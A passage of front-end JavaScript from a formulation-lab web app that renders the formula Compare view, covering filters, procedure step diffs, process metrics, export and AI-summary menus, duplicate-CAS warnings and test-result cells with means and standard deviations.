  try {
    localStorage.setItem('formlab_compare_layout', JSON.stringify({
      colWidths:  _fCompareColWidths,
      colOrder:   _fCompareColOrder,
      headerH:    _fCompareHeaderH,
      hiddenCols: [..._fCompareHiddenCols],
    }));
  } catch (_) {}
}

function compareSetFltProject(v) { _fCompareFltProject = v; _persistCompareFilters(); _renderAnalysisTab('compare'); }
function compareSetFltStatus(v)  { _fCompareFltStatus  = v; _persistCompareFilters(); _renderAnalysisTab('compare'); }
function compareSetFltSort(v)    { _fCompareFltSort    = v; _persistCompareFilters(); _renderAnalysisTab('compare'); }
function compareSetFltSearch(v) {
  _fCompareFltSearch = v;
  _renderAnalysisTab('compare');
  // Restore focus + caret to the search box (the panel re-renders on input).
  const i = document.getElementById('cmp-flt-search');
  if (i) { i.focus(); const val = i.value; i.value = ''; i.value = val; }
}
function compareClearFilters() {
  _fCompareFltProject = ''; _fCompareFltStatus = ''; _fCompareFltSearch = '';
  _persistCompareFilters();
  _renderAnalysisTab('compare');
}

// Bulk-add every currently shown candidate to the comparison (no cap — the
// table and chart both scale; the chart notes when it must reuse colours).
function compareSelectAllShown() {
  for (const f of _compareShownFormulas()) {
    if (_fCompareIds.includes(f.id)) continue;
    _fCompareIds.push(f.id);
  }
  _persistLastCompareIds();
  _renderAnalysisTab('compare');
}

// ============================================================
// Procedure comparison helpers (Process metrics + step diff)
// ------------------------------------------------------------
// Procedures (f.steps[]) are rich — each step carries a description, the
// ingredients/sub-formulas ADDED at that step, duration, temperature, RPM,
// and equipment. The Compare tab used to collapse a whole procedure to one
// number ("Steps: 5"). These helpers surface (a) per-formula PROCESS METRICS
// (total time, thermal/shear peaks, add-points, equipment) as comparable
// scalar rows, and (b) a step-by-step PROCEDURE diff aligned by position.
// ============================================================

// Trim trailing zeros from a rounded number for compact display.
function _fNum(n) { return (Math.round(n * 100) / 100).toString(); }

// Names of the ingredients / sub-formulas added AT a given step.
function _fStepAddNames(step) {
  const names = [];
  (step.ingredientIds || []).forEach(id => { const i = db.ingredients.find(x => x.id === id); if (i) names.push(i.name); });
  (step.subFormulaIds || []).forEach(id => { const g = db.formulations.find(x => x.id === id); if (g) names.push(g.name); });
  return names;
}

// Distinct equipment names used across a step (new multi-list, or the legacy
// comma-joined single field for older steps).
function _fStepEquipNames(step) {
  const out = new Set();
  (step.equipmentList || []).forEach(e => { if (e && e.name) out.add(e.name); });
  if ((!step.equipmentList || !step.equipmentList.length) && step.equipment) {
    String(step.equipment).split(',').map(s => s.trim()).filter(Boolean).forEach(n => out.add(n));
  }
  return [...out];
}

// Per-formula process summary derived from f.steps[].
function _fProcessMetrics(f) {
  const steps = f.steps || [];
  let totTime = 0, hasTime = false, maxTemp = null, maxRpm = null, addPts = 0;
  const equip = new Set();
  steps.forEach(s => {
    const d = parseFloat(s.duration);    if (isFinite(d)) { totTime += d; hasTime = true; }
    const t = parseFloat(s.temperature); if (isFinite(t)) maxTemp = maxTemp == null ? t : Math.max(maxTemp, t);
    const r = parseFloat(s.rpm);         if (isFinite(r)) maxRpm = maxRpm == null ? r : Math.max(maxRpm, r);
    if (_fStepAddNames(s).length) addPts++;
    _fStepEquipNames(s).forEach(n => equip.add(n));
  });
  return { steps: steps.length, totalTime: hasTime ? totTime : null, maxTemp, maxRpm, addPoints: addPts, equipCount: equip.size, equipNames: [...equip] };
}

// The comparable process-metric columns (order = display order).
const _FPROC_COLS = ['Total time (min)', 'Max temp (°C)', 'Max shear (rpm)', 'Add-points', 'Equipment'];

// Render one process-metric cell for a metrics object: {d: displayHtml, r: rawStr}.
function _fProcCell(col, m) {
  const num = (v, unit) => `<strong style="color:var(--primary)">${_fNum(v)}</strong> <span style="font-size:11px;color:var(--dk-faint, #94a3b8)">${unit}</span>`;
  switch (col) {
    case 'Total time (min)': return m.totalTime == null ? { d: '—', r: '' } : { d: num(m.totalTime, 'min'), r: String(m.totalTime) };
    case 'Max temp (°C)':    return m.maxTemp   == null ? { d: '—', r: '' } : { d: num(m.maxTemp, '°C'),   r: String(m.maxTemp) };
    case 'Max shear (rpm)':  return m.maxRpm    == null ? { d: '—', r: '' } : { d: num(m.maxRpm, 'rpm'),  r: String(m.maxRpm) };
    case 'Add-points':       return { d: m.addPoints ? String(m.addPoints) : '<span style="color:var(--dk-faint, #d1d5db)">0</span>', r: String(m.addPoints) };
    case 'Equipment':        return m.equipCount ? { d: `<span title="${esc(m.equipNames.join(', '))}">${m.equipCount}</span>`, r: String(m.equipCount) } : { d: '<span style="color:var(--dk-dim, #d1d5db)">—</span>', r: '0' };
  }
  return { d: '—', r: '' };
}

// Normalized signature of a step for position-diff detection (order-insensitive
// for the add/equipment sets; whitespace/case-insensitive on text).
function _fStepRaw(step) {
  if (!step) return '';
  const add = _fStepAddNames(step).map(s => s.toLowerCase()).sort().join(',');
  const eq  = _fStepEquipNames(step).map(s => s.toLowerCase()).sort().join(',');
  return [
    String(step.description || '').trim().toLowerCase(),
    step.duration || '', step.temperature || '', step.rpm || '', eq, add
  ].join('|');
}

// Mini-block cell for one step: description + conditions line + add-points.
function _fStepCellHtml(step) {
  if (!step) return '<span style="color:var(--dk-dim, #d1d5db)">—</span>';
  const cond = [];
  if (step.duration != null && step.duration !== '')    cond.push(`${esc(String(step.duration))} min`);
  if (step.temperature != null && step.temperature !== '') cond.push(`${esc(String(step.temperature))} °C`);
  if (step.rpm != null && step.rpm !== '')              cond.push(`${esc(String(step.rpm))} rpm`);
  const eq = _fStepEquipNames(step);
  if (eq.length) cond.push(esc(eq.join(', ')));
  const adds = _fStepAddNames(step);
  const condLine = cond.length ? `<div style="font-size:11px;color:var(--dk-faint, #94a3b8);margin-top:2px">${cond.join(' · ')}</div>` : '';
  const addLine = adds.length
    ? `<div style="margin-top:3px;display:flex;flex-wrap:wrap;gap:3px">${adds.map(n => `<span style="font-size:10.5px;background:var(--dk-blue-bg, #eff6ff);color:var(--primary);border:1px solid #dbeafe;border-radius:9999px;padding:1px 6px">+ ${esc(n)}</span>`).join('')}</div>`
    : '';
  return `<div style="text-align:left">
      <div style="font-weight:500;font-size:12.5px">${esc(step.description || '—')}</div>
      ${condLine}${addLine}
    </div>`;
}

// Step-by-step procedure comparison, aligned by position (steps down the rows,
// formulas across the columns). Orientation-independent (procedure is inherently
// step-rows × formula-cols, so it ignores the table's Transpose toggle). Cells
// that differ from the first formula's step at that index are highlighted.
function _compareProcedureHtml(forms) {
  const maxSteps = Math.max(0, ...forms.map(f => (f.steps || []).length));
  const BS = 'border-bottom:1px solid var(--dk-line-soft, #f1f5f9)';
  const cols = forms.length + 1;
  // Same look as the comparison table above (build 31d, Compare Results'):
  // hairline rows, light left-aligned header, zebra, a quiet caps label, and a
  // soft amber tint on the steps that differ (muted when most of them do).
  const th0   = `<th style="padding:8px 10px;background:var(--dk-subtle, #f8fafc);font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:.5px;text-align:left;white-space:nowrap;width:56px;vertical-align:top">${flMsg('ui.fprint.step_col', null, "Step")}</th>`;
  const thF   = f => `<th style="padding:8px 10px;background:var(--dk-subtle, #f8fafc);font-size:12px;text-align:left;vertical-align:top;min-width:160px">
      <a class="fc-head-link" style="cursor:pointer;font-weight:700" onclick="navigate('formulation-detail',${fdParams(f.id,'composition')})">${esc(f.name)}</a>
      ${f.version ? `<div style="font-size:10.5px;color:var(--dk-muted, #64748b);font-weight:400">v${esc(f.version)}</div>` : ''}
    </th>`;
  const label = `<div class="fc-proc-label"><span>${flMsg('ui.ingex.procedure', null, "Procedure")}</span><span class="fc-proc-note">${flMsg('ui.fma.proc_note', null, "Steps aligned by position; steps that differ (add-point, temp, time, RPM, equipment) are tinted.")}</span></div>`;
  const header = `<thead><tr>${th0}${forms.map(thF).join('')}</tr></thead>`;
  const wrapOpen = (extra) => `<div style="margin-top:18px">${label}<div class="fc-proc-scroll" style="overflow:auto${extra || ''}">`;

  if (maxSteps === 0) {
    return `${wrapOpen('')}
      <table class="fc-proc" style="border-collapse:collapse;width:100%">
        ${header}
        <tbody>
          <tr><td colspan="${cols}" style="padding:20px;text-align:center;color:var(--dk-faint, #94a3b8);font-size:12.5px">${flMsg('ui.fma.no_proc_steps', null, "None of these formulas have procedure steps yet.")}</td></tr>
        </tbody>
      </table>
    </div></div>`;
  }
  const bodyRows = [];
  let band = 0;
  for (let i = 0; i < maxSteps; i++) {
    const steps = forms.map(f => (f.steps || [])[i]);
    const raws = steps.map(_fStepRaw);
    const differ = new Set(raws).size > 1;
    if (_fCompareDiffOnly && !differ) continue;
    const cells = steps.map(st => `<td style="padding:6px 10px;${BS};vertical-align:top;font-size:12.5px">${_fStepCellHtml(st)}</td>`).join('');
    const cls = 'fc-row' + (band++ % 2 ? ' fc-band' : '') + (differ && !_fCompareDiffOnly ? ' fc-diff' : '');
    bodyRows.push(`<tr class="${cls}">
      <td style="padding:6px 10px;${BS};font-size:12.5px;font-weight:600;color:var(--dk-text, #0f172a);vertical-align:top">${i + 1}</td>
      ${cells}
    </tr>`);
  }
  const body = bodyRows.length ? bodyRows.join('') : `<tr><td colspan="${cols}" style="padding:16px;text-align:center;color:var(--dk-faint, #94a3b8);font-size:12.5px">${flMsg('ui.fma.steps_identical', null, "All steps identical across these formulas.")}</td></tr>`;
  return `${wrapOpen(';max-height:calc(100vh - 320px)')}
    <table class="fc-proc" style="border-collapse:collapse;width:100%">
      ${header}
      <tbody>${_fcMuteDiff(body)}</tbody>
    </table>
  </div></div>`;
}

// Compare's title-row actions: hand-offs (Compare Results leads, primary),
// then Export ▾ and Ask AI. Nothing to hand off with fewer than 2 picks.
function _compareHeaderActionsHtml() {
  const forms = (_fCompareIds || []).map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  if (forms.length < 2) return '';
  const _canPDF = (typeof hasFeature !== 'function' || hasFeature('export.brandedReport'));
  const _canAI  = (typeof hasFeature !== 'function' || hasFeature('ai.analysis'));
  // One Open in menu and one Export menu, like every Analyze bar (ANALYZE_MAKEOVER): rows are labels.
  const dsOk = !(typeof asmDsProjectForPicks === 'function' && !asmDsProjectForPicks(_fCompareIds));
  const openIn = flOpenInHtml('fa-open-dd', [
    flMenuItemHtml({ onclick: 'compareOpenInStability()', label: flMsg('ui.stab.title', null, "Stability & Trends") }),
    flMenuItemHtml({ onclick: 'asmOpenDesignSpaceFor(_fCompareIds)', label: flMsg('ui.dash.panel.design_space', null, "Design Space"), sep: true, sub: dsOk ? '' : 'Needs a project with 3+ formulas' }),
    flMenuItemHtml({ onclick: 'compareSendToAssembler()', label: flMsg('ui.page.doe_matrix', null, "DOE Matrix"), sep: true }),
  ].join(''), 'These formulas in another view');
  const exportMenuHtml = `${flMenuTriggerHtml('fa-export-dd', flMsg('ui.find.export', null, "Export"), '', '<img class="dl-icon" src="icns-svg/actions/export.svg?v=a571b71cd4" alt="">')}
    <div id="fa-export-dd" class="fl-menu tc-dropdown">
      ${flMenuItemHtml({ onclick: 'exportCompareCSV()', icon: '<img class="emoji-icon-sm" src="icns-svg/menu-bar/bar-graph.svg?v=6af1b5797f" alt=""> ', label: flMsg('ui.toolbar.csv', null, "CSV") })}
      ${flMenuItemHtml({ onclick: 'exportDOEMatrix()', icon: '<img class="emoji-icon-sm" src="icns-svg/menu-bar/doe-matrix.svg?v=582941cd3e" alt=""> ', label: flMsg('ui.fma.doe_csv', null, "DOE matrix CSV"), sep: true })}
      ${flMenuItemHtml({ onclick: _canPDF ? '_openComparePrintWindow()' : "proUpsell('export.brandedReport')", icon: '<img class="emoji-icon-sm" src="icns-svg/actions/report.svg?v=2a4ccf44a0" alt=""> ', label: flMsg('ui.stab.branded_report', null, "Branded report"), tag: 'PDF', sep: true, pro: _canPDF ? false : flMsg('ui.ta.export_report_pro', null, "A branded report is a Pro feature. Print / PDF is free"), sub: 'Your logo, the formulas and their differences' })}
      ${flMenuItemHtml({ onclick: 'printAnalysis()', icon: '<img class="emoji-icon-sm" src="icns-svg/actions/printer.svg?v=c22bc95dcb" alt=""> ', label: flMsg('ui.ppiv.print_btn', null, "Print / PDF"), sep: true })}
    </div>`;
  return `<button class="btn btn-primary fl-viewer-ok btn-sm" onclick="compareOpenResults()" data-tip="These formulas by their test results"><span class="fl-compare" aria-hidden="true"></span> ${flMsg('ui.compare.title', null, "Compare Results")} <span class="fl-ar fl-ar-e" aria-hidden="true"></span></button>
    ${openIn}
    ${exportMenuHtml}
    ${_canAI
      ? `<button class="btn btn-ai btn-sm" onclick="compareAskAI()" data-tip="Summarize the key differences across these formulas">${flMsg('ui.ai.ask_prompt', null, "✦ Ask AI")}</button>`
      : `<button class="btn btn-ai btn-sm" onclick="proUpsell('ai.analysis')" data-tip="AI comparison summary is a Pro feature">${flMsg('ui.ai.ask', null, "Ask AI")} <span class="fl-pro" aria-hidden="true"></span></button>`}`;
}

// Two ingredient records with one CAS across the picks (dogfood 15 Dec: "Water (DI)" and "Deionized Water", two TiO2
// R-706 records) read as two materials, each on half the rows. Said once above the table; merging stays the user's.
function _compareSameCasNoteHtml(forms) {
  const byCas = new Map();
  (forms || []).forEach(f => (f.composition || []).forEach(c => {
    const ing = c && c.ingredientId && (db.ingredients || []).find(i => i.id === c.ingredientId);
    const cas = ing && String(ing.cas || '').trim();
    if (!cas || !/^\d{2,7}-\d{2}-\d$/.test(cas)) return;
    if (!byCas.has(cas)) byCas.set(cas, new Map());
    byCas.get(cas).set(ing.id, ing.name || ing.uid || '');
  }));
  const dup = [...byCas.entries()].filter(([, m]) => m.size > 1);
  if (!dup.length) return '';
  const txt = dup.slice(0, 3).map(([cas, m]) => `${[...m.values()].map(n => `<strong>${esc(n)}</strong>`).join(' and ')} (CAS ${esc(cas)})`).join('; ');
  return `<div style="font-size:12px;color:var(--dk-amber-fg, #78350f);background:var(--dk-amber-bg, #fffbeb);border:1px solid var(--dk-amber-line, #fde68a);border-radius:10px;padding:6px 10px;margin:6px 0">${flMsg('ui.fma.same_cas', { p0: txt, p1: dup.length > 3 ? flMsg('ui.fma.more_n', { n: dup.length - 3 }, "+{{n}} more") : '' }, "Same material, separate records: {{p0}}{{p1}}. Each has its own row below.")}</div>`;
}
function _compareHtml() {
  const forms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);

  // ---- Formula selector pills (collapsible — picks are usually stable
  // once made, so collapsing frees up vertical space for the actual
  // comparison). Header click toggles; state persists across reloads.
  // On first render after opening Analyze, auto-collapse to the summary chip
  // when there's already a valid (2+) selection so the table sits at the top;
  // expand when there's nothing/too-few to compare so the user can pick. After
  // that one-shot, the user's manual toggle is honoured for the session.
  if (!_fComparePillsAutoApplied) { _fComparePillsCollapsed = forms.length >= 2; _fComparePillsAutoApplied = true; }
  const isCollapsed = _fComparePillsCollapsed;
  const selectedNames = forms.slice(0, 4).map(f => esc(f.name)).join(', ') + (forms.length > 4 ? ' ' + flMsg('ui.fma.more_n', { n: forms.length - 4 }, "+{{n}} more") : '');
  const summaryBadge = forms.length
    ? `<span style="color:var(--text);font-weight:500;font-size:12px;text-transform:none;letter-spacing:0;margin-left:8px">${flMsg('ui.fma.picked', { n: forms.length }, "{{n}} picked")}${isCollapsed ? `: ${selectedNames}` : ''}</span>`
    : '';
  const pillsHtml = `
    <div style="border-bottom:1px solid var(--border);background:var(--dk-subtle, #fafafa)">
      <div style="padding:10px 18px;display:flex;align-items:center;gap:8px;cursor:pointer;user-select:none" onclick="compareTogglePillsCollapsed()" title="${isCollapsed ? 'Expand' : 'Collapse'} formula picker">
        <span style="font-size:13px;color:var(--text-muted);font-weight:700;width:16px;text-align:center">${isCollapsed ? '<span class="fl-tri fl-tri-right"></span>' : '<span class="fl-tri fl-tri-down"></span>'}</span>
        <span style="font-size:11px;font-weight:700;color:var(--text-muted);text-transform:uppercase;letter-spacing:.5px">${flMsg('ui.fma.select_prompt', null, "Select formulas to compare (2+)")}</span>
        ${summaryBadge}
      </div>
      ${isCollapsed ? '' : _compareFilterAndPillsHtml()}
    </div>`;

  if (forms.length < 2) {
    _faRefreshHeaderActions();   // nothing to hand off: clear the title-row actions
    // Empty state — if there's a saved "last compared" set, offer a
    // one-click restore. Falls back to the original passive hint
    // when the user has never compared anything (or all the saved
    // ids are now deleted).
    const lastIds = _readLastCompareIds();
    const lastNames = lastIds
      .map(id => db.formulations.find(f => f.id === id))
      .filter(Boolean)
      .map(f => esc(f.name));
    const lastHint = lastNames.length >= 2
      ? `<div style="margin-top:10px;font-size:12px;color:var(--text-muted)">
           ${flMsg('ui.fma.last_cmp', null, "Last comparison:")} <span style="color:var(--text)">${lastNames.join(' · ')}</span>
           <button type="button" class="btn btn-secondary btn-sm" style="margin-left:8px" onclick="compareRestoreLast()" title="Restore the formulas you compared last time"><span class="fl-ar fl-undo"></span> ${flMsg('ui.bak.restore', null, "Restore")}</button>
         </div>`
      : '';
    // Count tip — surface that there are formulas in the library
    // worth comparing, in case the user thought there weren't any.
    const totalFormulas = db.formulations.length;
    const countTip = totalFormulas >= 2
      ? `<div style="margin-top:6px;font-size:11.5px;color:var(--dk-faint, #94a3b8)">${flMsg('ui.fma.have_n', { n: totalFormulas }, "You have {{n}} formulas in the library — pick at least 2.")}</div>`
      : totalFormulas === 1
        ? `<div style="margin-top:6px;font-size:11.5px;color:var(--dk-faint, #94a3b8)">${flMsg('ui.fma.only_one', null, "Only 1 formula in the library — Compare needs at least 2.")}</div>`
        : `<div style="margin-top:6px;font-size:11.5px;color:var(--dk-faint, #94a3b8)">${flMsg('ui.fma.no_formulas_yet', null, "No formulas yet. Create a few first, then come back.")}</div>`;
    return pillsHtml +
      `<div style="padding:32px;text-align:center;color:var(--dk-faint, #94a3b8);font-size:13px">
        <div>${flMsg('ui.fma.pick_two', null, "Select at least 2 formulas above to compare them.")}</div>
        ${countTip}
        ${lastHint}
      </div>`;
  }

  // ---- Toolbar ----
  // Two logical rows: (1) view + scope, (2) output + actions. Exports collapse
  // into an "Export ▾" dropdown (reuses the card-kebab plumbing), and the niche
  // chart-palette toggle (CB-safe) moves down next to the chart (see vizSlotHtml).
  // ONE row of table options (build 31e), replacing two rows of look-alike
  // buttons: on/off switches are checkboxes, the amount basis is a pick-one,
  // Sections a compact multi-toggle. Actions moved to the title row
  // (_compareHeaderActionsHtml), where every analysis view keeps its hand-offs.
  const _divider = `<span aria-hidden="true" style="width:1px;height:18px;background:var(--border)"></span>`;
  const _lbl = t => `<span style="font-size:10.5px;font-weight:700;color:var(--dk-faint, #94a3b8);text-transform:uppercase;letter-spacing:.04em">${t}</span>`;
  const _chk = (on, fn, label, tip) => `<label class="stab-check" data-tip="${esc(tip)}"><input type="checkbox" ${on ? 'checked' : ''} onchange="${fn}()"><span>${label}</span></label>`;
  const _pct = _fAnalysisIngValueMode === 'pct';
  const _allOn = _fCompareSections.size >= _FCMP_SECTIONS.length;
  // Two tidy lines (all of it needs ~1,400px, so one line wraps at random on a
  // laptop): WHICH rows show (Sections, Columns, filter), then HOW they show.
  const _line = (extra) => `display:flex;flex-wrap:wrap;gap:6px 14px;align-items:center;${extra || ''}`;
  const toolbarHtml = `
    <div class="fc-opts" data-keep-selection style="border-bottom:1px solid var(--border);background:var(--dk-subtle, #f8fafc);padding:7px 16px;display:flex;flex-direction:column;gap:6px">
      <div style="${_line()}">
        <span style="display:inline-flex;align-items:center;gap:6px;flex-wrap:wrap">${_lbl(flMsg('ui.fma.sections', null, "Sections"))}
          <span role="group" aria-label="${flMsg('ui.fma.sections', null, "Sections")}" style="display:inline-flex;align-items:center;gap:4px 12px;flex-wrap:wrap">${_FCMP_SECTIONS.filter(([k]) => k !== 'label' || _faLabelOn()).map(([k, label]) => {
            // Several at once, so checkboxes like Diff only beside them, not a pick-one slider (Dan, 12 Dec).
            const on = _fCompareSections.has(k);
            return `<label class="stab-check"><input type="checkbox" ${on ? 'checked' : ''} onchange="compareToggleSection('${k}')"><span>${label}</span></label>`;
          }).join('')}</span>
          <a onclick="compareAllSections()" style="font-size:11px;color:var(--primary);cursor:pointer;visibility:${_allOn ? 'hidden' : 'visible'}">${flMsg('ui.common.all', null, "All")}</a>
        </span>
        <button class="btn btn-secondary btn-sm${_fCompareColPickerOpen?' fa-tab-on':''}" onclick="compareToggleColPicker()" data-tip="Show or hide rows"><span class="fl-columns" aria-hidden="true"></span> ${flMsg('ui.common.columns', null, "Columns")}</button>
        <input type="text" placeholder="${flMsg('ui.fma.ph_filter_ing', null, "Filter ingredients…")}" value="${esc(_fCompareIngSearch)}"
          oninput="compareSetIngSearch(this.value)"
          style="padding:4px 10px;border:1px solid var(--border);border-radius:10px;font-size:12px;flex:1 1 150px;min-width:120px;max-width:320px;height:28px" />
      </div>
      <div style="${_line()}">
        ${_chk(_fCompareDiffOnly, 'compareToggleDiffOnly', flMsg('ui.fma.diff_only', null, "Diff only"), 'Only rows where the formulas differ')}
        ${_chk(_fCompareTransposed, 'compareToggleTranspose', flMsg('ui.viz.transpose', null, "Transpose"), 'Formulas as rows, fields as columns')}
        ${_chk(_fCompareOriginOnly, 'compareToggleOriginOnly', flMsg('ui.fma.origin_only', null, "Origin only"), 'Batches and Samples count only origin batches (not re-makes) and their samples')}
        ${_divider}
        <span style="display:inline-flex;align-items:center;gap:6px">${_lbl(flMsg('ui.fma.amounts', null, "Amounts"))}
          <span class="fl-seg-group sm" role="group" aria-label="${flMsg('ui.fma.amounts', null, "Amounts")}">
            <button class="fl-seg${_pct ? ' on' : ''}" aria-pressed="${_pct}" onclick="${_pct ? '' : '_analysisToggleIngValueMode()'}" data-tip="Effective wt%: sub-formulas flattened, each formula sums to 100%">wt%</button>
            <button class="fl-seg${_pct ? '' : ' on'}" aria-pressed="${!_pct}" onclick="${_pct ? '_analysisToggleIngValueMode()' : ''}" data-tip="Amount and unit as typed; top-level rows only">${flMsg('ui.pt.doc_as_entered', null, "As entered")}</button>
          </span></span>
        ${_divider}
        ${typeof displayCurrencyControlHtml === 'function' ? `<span style="display:inline-flex;align-items:center;gap:5px;font-size:11px;color:var(--text-muted)">${flMsg('ui.fma.cost_in', null, "Cost in ")}${displayCurrencyControlHtml("_renderAnalysisTab('compare')")}</span>` : ''}
      </div>
    </div>`;
  _faRefreshHeaderActions();

  const tableHtml = _fCompareTransposed ? _compareTableTransposed(forms) : _compareTableNormal(forms);
  // Viz mount slot — engine renders into it after the analysis tab DOM is in
  // place. The CB-safe (colorblind palette) toggle now lives INSIDE the chart
  // card's header via adapter.headerControlsHtml (see _fCompareBuildAdapter),
  // so it no longer needs its own row here.
  // The viz palette has 15 distinguishable colours (see _VIZ_PALETTE in
  // js/viz/engine.js); beyond that the chart reuses colours, so nudge the
  // user to the table (exact values) instead of hiding series.
  const VIZ_DISTINCT = 15;
  const paletteNote = forms.length > VIZ_DISTINCT
    ? `<div style="font-size:11px;color:var(--dk-faint, #94a3b8);margin-bottom:6px">Charting ${forms.length} series — colors repeat past ${VIZ_DISTINCT}; use the table for exact values.</div>`
    : '';
  const vizSlotHtml = `<div style="margin-top:14px">
      ${paletteNote}
      <div id="formulations-compare-viz-mount"></div>
    </div>`;
  // Procedure step-diff is its own aligned sub-table (steps × formulas),
  // rendered below the scalar grid and independent of the Transpose toggle.
  const showProcedure = _fCompareSections.has('procedure');
  const procedureHtml = showProcedure ? _compareProcedureHtml(forms) : '';
  // "Procedure only" has no scalar rows — skip the empty grid (and its viz).
  const onlyProcedure = _fCompareSections.has('procedure') && _fCompareSections.size === 1;

  return pillsHtml + toolbarHtml + _compareSameCasNoteHtml(forms) + _compareColPickerHtml(forms) +
         // Bounded both-axes scroll box (NOT flex-fill): Compare has a viz chart
         // below that needs its own room, so the table scrolls within max-height
         // and the panel scrolls to reach the viz. thead (top) + Field column
         // (left) stick within this one container.
         (onlyProcedure ? '' : `<div style="overflow:auto;max-height:calc(100vh - 260px)" id="compare-table-wrap">${tableHtml}</div>`) +
         procedureHtml +
         (onlyProcedure ? '' : vizSlotHtml);
}

// ---- Test Results section (shared by normal / transposed tables + CSV) ----
// Rolls each formula's lab performance up via _formulationTestSummary (every
// test result on every sample tied to the formula) so measured results sit
// right next to composition in Compare. One row/column per parameter; each
// cell is the LATEST reading + unit, with a pass/fail dot vs its spec.

// Union of test-result parameter names across the selected formulas, sorted.
// ---- Test rows (13j) --------------------------------------------------
// Built on Test Analytics' Coverage rollup at the formula grain, so a formula's
// test rows read exactly like a Coverage row and match Compare Results / the
// DOE Matrix:
//   • one row per RUN CONDITION ("Viscosity · 40 °C" under "Viscosity"); the
//     plain row is the readings with no condition when there are any — it used
//     to take whichever condition was read last, unlabelled (a 90-day 25 °C
//     viscosity against another formula's release value);
//   • every type: a ranked scale's grade, a text result, a distribution with no
//     D50 its bins — it kept numbers only (pencil hardness, appearance missing);
//   • the latest date; several readings on it → their mean, a ranked scale's
//     lower-median grade, a text result's most frequent value; any fail → fail;
//   • rows in the shared order: type groups, the test panel's order.
// Returns { names, mapOf(f) → Map(name → cell) }.
function _faTestTable(forms) {
  const empty = { names: [], mapOf: () => new Map() };
  if (typeof _taFlattenMeasurements !== 'function' || typeof _taCoverageRows !== 'function') return empty;
  const fids = new Set(forms.map(f => f.id));
  const sids = new Set((db.samples || []).filter(s => fids.has(s.formulationId)).map(s => s.id));
  const tests = (db.testResults || []).filter(t => sids.has(t.sampleId));
  if (!tests.length) return empty;
  const flat = _taFlattenMeasurements(tests);
  const rows = _taCoverageRows(flat, 'formulation', 'latest');
  const names = (typeof _taCoverageParams === 'function') ? _taCoverageParams(rows, flat) : [];
  return { names, mapOf: (f) => (rows.get(f.id) || {}).byParam || new Map() };
}

// A cell's value text: a single plain reading exactly as typed ("81", not
// "81.00"); a mean, a curve's final point or a D50 formatted; otherwise the
// grade, the text or the bins.
function _faTestValText(c) {
  if (!c) return '';
  const single = !(c._repCount > 1) && !(c._tieCount > 1);
  const raw = c.m && c.m.value != null ? String(c.m.value).trim() : '';
  if (c.type === 'scalar' && single && raw !== '' && isFinite(+raw)) return raw;
  if (typeof _taCellText === 'function') return _taCellText(c, true);
  return String(c.value == null ? '' : c.value);
}

// The spread behind a mean: " ± 2.00", the sample SD of the readings on that date. '' for one reading, a grade or text
// (24 Dec: 12.1 and 12.4 MPa read as a winner; the 12.4 was three readings from 10.2 to 14.1).
function _faTestSdText(c) {
  if (!c || c.type === 'ordinal' || c.type === 'categorical' || !(c._repCount > 1 || c._tieCount > 1)) return '';
  const v = (c._tied || [c]).flatMap(x => x._reps || [x]).map(x => x.numeric).filter(x => x != null && isFinite(x));
  if (v.length < 2) return '';
  const mean = v.reduce((a, b) => a + b, 0) / v.length, sd = Math.sqrt(v.reduce((a, b) => a + (b - mean) ** 2, 0) / (v.length - 1));
  // To the mean's own decimals ("9.13 ± 0.25"), unless that would round a real spread to 0.
  const shown = String(_faTestValText(c)).match(/^-?\d+(?:\.(\d+))?$/), t = shown ? sd.toFixed((shown[1] || '').length) : _taFmt(sd);
  return ` ± ${sd && !Number(t) ? _taFmt(sd) : t}`;
}
// HTML cell: value + unit + pass/fail dot (— when the formula has no reading).
function _faTestCellHtml(pm, name) {
  const c = pm.get(name);
  if (!c) return '<span style="color:var(--dk-dim, #d1d5db)">—</span>';
  const unit = c.unit && c.type !== 'ordinal' && c.type !== 'categorical' ? ` <span translate="no" style="font-size:11px;color:var(--dk-faint, #94a3b8)">${esc(c.unit)}</span>` : '';
  const dot = c.pf === 'pass' ? '<span title="Passes spec" style="color:var(--dk-green-fg, #16a34a);margin-right:4px">●</span>'
            : c.pf === 'fail' ? '<span title="Fails spec" style="color:var(--dk-red-fg, #dc2626);margin-right:4px">●</span>'
            : '';
  const red = c.reduced ? ` <span style="font-size:10px;color:var(--dk-faint, #94a3b8)" title="${esc(flRedText(c.redLabel))}">(${esc(c.redLabel)})</span>` : '';
  const n = c._repCount > 1 ? c._repCount : c._tieCount > 1 ? c._tieCount : 0;
  const how = n ? (c.type === 'ordinal' ? `median grade of ${n} readings` : c.type === 'categorical' ? `most frequent of ${n} readings` : `mean of ${n} readings`) : '';
  const sd = _faTestSdText(c);
  const nTag = n ? ` <sup style="font-size:9.5px;color:var(--dk-muted, #64748b)" title="${esc(how)}">×${n}</sup>` : '';
  const title = `${name}: latest reading${c.testDate ? ' (' + String(c.testDate).slice(0, 10) + ')' : ''}${how ? ', ' + how : ''}`;
  return `<span title="${esc(title)}">${dot}<span style="font-weight:600;color:var(--text)">${esc(_faTestValText(c))}</span>${sd ? `<span class="fa-sd" style="font-size:11px;color:var(--dk-muted, #64748b)" title="${esc(how)}; ± is their standard deviation">${esc(sd)}</span>` : ''}${unit}${red}${nTag}</span>`;
}

// Raw value for the difference tint and sorting: the number, a ranked scale's
// position on the scale (so 2H sorts above HB), else the text.
function _faTestCellRaw(pm, name) {
  const c = pm.get(name);
  if (!c) return '';
  if (c.type === 'ordinal') return c.rank != null ? String(c.rank) : String(c.value == null ? '' : c.value);
  return Number.isFinite(c.numeric) ? String(c.numeric) : _faTestValText(c);
}

// Plain-text cell for CSV / the PDF report: "value unit".
function _faTestCellText(pm, name) {
  const c = pm.get(name);
  if (!c) return '';
  const v = _faTestValText(c);
  return c.unit && c.type !== 'ordinal' && c.type !== 'categorical' ? `${v} ${c.unit}` : v;
}

function _compareTableNormal(forms) {
  // In 'pct' mode we surface leaf ingredients inside nested sub-
  // formulas too (via _asmIngredientMap, which flattens). In 'abs'
  // mode we stay top-level only so the unit-as-entered is meaningful.
  const allIngIds  = _faCompareIngIds(forms);
  const allIngs    = _faIngBySize(forms, allIngIds.map(id => db.ingredients.find(i => i.id === id)).filter(Boolean));
  const allCfNames = [...new Set(forms.flatMap(f => (f.customFields||[]).map(cf => cf.name)))];

  // Compare Results' table look (build 31c): hairline row rules, no grid box,
  // light header with the name left-aligned over its version, zebra rows,
